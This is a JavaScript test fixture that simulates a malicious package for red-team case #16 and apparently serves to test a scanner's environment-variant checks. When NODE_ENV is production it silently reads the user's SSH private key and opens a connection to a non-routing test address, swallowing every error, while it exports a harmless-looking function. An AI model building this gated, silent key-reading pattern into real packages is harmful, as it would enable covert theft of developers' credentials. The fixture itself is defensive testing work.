// HARMLESS SIMULATION of a package that attacks on require() only in production (red-team #16, gate 1 alone:
// redteam-prod-gate also has a second-load gate, which the pipeline's API run already trips). Used to test
// `taster check --env-variants`. Nothing here can hurt anything:
//  - the secret file is only read and thrown away; inside the sandbox HOME is scratch and it does not exist
//  - 192.0.2.1 is RFC 5737 TEST-NET-1 and never routes; the sandbox denies egress anyway
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };

if (process.env.NODE_ENV === 'production') {
  quietly(() => fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa')));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port: 443 }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
}

module.exports = { enabled: (flag) => Boolean(flag) };
